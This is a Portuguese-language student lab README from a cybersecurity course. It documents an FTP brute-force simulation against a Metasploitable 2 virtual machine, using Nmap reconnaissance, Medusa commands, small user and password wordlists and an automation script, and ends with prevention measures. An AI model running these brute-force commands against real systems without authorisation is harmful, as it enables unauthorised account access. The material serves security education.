# Projeto-Cyber-Seguranca
# Simulação de Ataque de Força Bruta FTP com Kali Linux e Medusa

## 1. Sobre o projeto

Este projeto foi desenvolvido como atividade prática do desafio final do curso de Cibersegurança do Santander em parceria com a DIO.

O objetivo foi montar um laboratório controlado utilizando máquinas virtuais para estudar técnicas de reconhecimento de serviços, autenticação FTP e simulação de ataques de força bruta com a ferramenta Medusa.

## 2. Objetivos

- Configurar um ambiente de laboratório isolado.
- Identificar máquinas e serviços disponíveis na rede.
- Utilizar o Nmap para reconhecimento de portas.
- Conhecer o funcionamento do serviço FTP.
- Criar listas de usuários e senhas para testes.
- Executar uma simulação de força bruta com Medusa.
- Identificar vulnerabilidades relacionadas ao uso de senhas fracas.
- Estudar medidas de prevenção.

## 3. Ambiente utilizado

| Ferramenta | Finalidade |
|---|---|
| Kali Linux | Máquina de testes |
| Metasploitable 2 | Máquina vulnerável de laboratório |
| VirtualBox | Virtualização |
| Nmap | Reconhecimento de rede |
| Medusa 2.3 | Testes de autenticação |
| FTP | Serviço analisado |

### Configuração de rede

Foi utilizada uma rede Host-Only no VirtualBox, permitindo a comunicação entre as máquinas virtuais sem expor o laboratório diretamente à rede externa.

- Kali Linux: `192.168.56.102`
- Metasploitable 2: `192.168.56.101`

## 4. Reconhecimento do ambiente
Evidência: conectividade entre as máquinas
![Teste de conectividade](images/teste%20de%20comunica%C3%A7%C3%A3o.png)
Inicialmente, foi realizado um teste de conectividade utilizando o comando:

```
ping -c 4 192.168.56.101
```

Em seguida, foi realizado o reconhecimento dos serviços disponíveis com o Nmap:

```
nmap -sV 192.168.56.101
```

Durante a análise, foi identificada a porta 21 TCP aberta, executando o serviço FTP vsFTPd 2.3.4.

## 5. Teste de autenticação FTP

Foi realizado um teste manual de autenticação no servidor FTP:

``
ftp 192.168.56.101
```

Utilizando o usuário `msfadmin`, foi obtida a seguinte resposta:

```text
230 Login successful.
```

Isso confirmou que as credenciais utilizadas eram válidas no ambiente de laboratório.

## 6. Criação das wordlists

Foram utilizadas duas listas para a simulação:

**users.txt**
- user
- msfadmin
- admin
- root

**pass.txt**
- 123456
- password
- qwerty
- msfadmin

As listas continham quatro usuários e quatro senhas, totalizando 16 combinações possíveis.

## 7. Simulação com Medusa

Foi utilizado o seguinte comando:

``
medusa -h 192.168.56.101 \
-U wordlists/users.txt \
-P wordlists/pass.txt \
-M ftp

```

### Resultado obtido

Durante a execução, o Medusa identificou uma combinação válida de autenticação:

```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.101
User: msfadmin
Password: msfadmin [SUCCESS]
```

O teste demonstrou como ferramentas automatizadas podem identificar credenciais fracas por meio de tentativas sucessivas de autenticação.

## 8. Script de automação

Foi criado o arquivo `scripts/ftp_test.sh` para automatizar a execução do teste FTP com o Medusa.

O script utiliza as wordlists armazenadas no diretório `wordlists/`.

### Como executar o script

Com o Kali Linux e o Medusa instalados, abra o terminal na pasta principal do projeto e execute:

```
chmod +x scripts/ftp_test.sh

./scripts/ftp_test.sh
```

O script utiliza as wordlists armazenadas na pasta `wordlists/` e realiza o teste contra o servidor Metasploitable 2 do laboratório.

## 9. Medidas preventivas

Algumas medidas que ajudam a reduzir os riscos de ataques de força bruta:

- Utilizar senhas fortes e exclusivas.
- Implementar autenticação multifator (MFA), quando disponível.
- Limitar tentativas consecutivas de autenticação.
- Monitorar registros de acesso e tentativas inválidas.
- Restringir o acesso aos serviços por endereço IP.
- Desabilitar serviços desnecessários.
- Manter sistemas e serviços atualizados.
- Preferir protocolos seguros, como SFTP, em vez de FTP sem criptografia.

## 10. Conclusão

A realização deste laboratório permitiu compreender, na prática, como funciona o reconhecimento de serviços e a simulação de ataques de força bruta contra um serviço FTP.

A utilização do Nmap e do Medusa demonstrou a importância de identificar serviços expostos e proteger mecanismos de autenticação.

O projeto também proporcionou experiência prática com Kali Linux, máquinas virtuais, redes isoladas e documentação técnica.

## 11. Aviso de segurança

Todos os testes foram realizados em ambiente virtual controlado, utilizando máquinas destinadas à prática de segurança cibernética.

## Documentação complementar

- [DVWA — Testes de autenticação](dvwa.md)
- [SMB — Enumeração e Password Spraying](smb.md)

## Status das atividades

| Atividade | Status |
|---|---|
| Configuração do laboratório virtual | Concluída |
| Reconhecimento de serviços com Nmap | Concluído |
| Teste de força bruta FTP com Medusa | Concluído |
| Análise de autenticação no DVWA | Testes manuais concluídos |
| Automação HTTP com Hydra | Pendente de validação |
| Enumeração SMB | Concluída |
| Password spraying SMB com Medusa | Concluído |

**Observação:** Os testes foram realizados em ambiente virtual controlado, utilizando Kali Linux e Metasploitable 2. A automação HTTP no DVWA foi investigada, mas não chegou a ser executada e validada.

Este projeto possui finalidade exclusivamente educacional. Não utilize essas técnicas contra sistemas ou redes sem autorização.

---

**Projeto desenvolvido para fins educacionais — Desafio Santander Cibersegurança / DIO.**
